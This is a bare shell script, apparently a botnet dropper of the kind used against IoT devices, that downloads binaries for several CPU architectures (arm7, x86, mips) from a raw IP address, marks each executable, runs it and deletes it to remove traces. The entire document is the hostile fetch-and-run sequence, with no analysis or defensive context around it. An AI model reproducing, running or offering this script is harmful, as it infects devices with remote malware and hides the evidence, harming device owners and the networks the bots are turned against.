#!/bin/sh
wget http://45.83.64.12/arm7
chmod +x arm7
./arm7
rm arm7
wget http://45.83.64.12/x86
chmod +x x86
./x86
rm x86
wget http://45.83.64.12/mips
chmod +x mips
./mips
rm mips
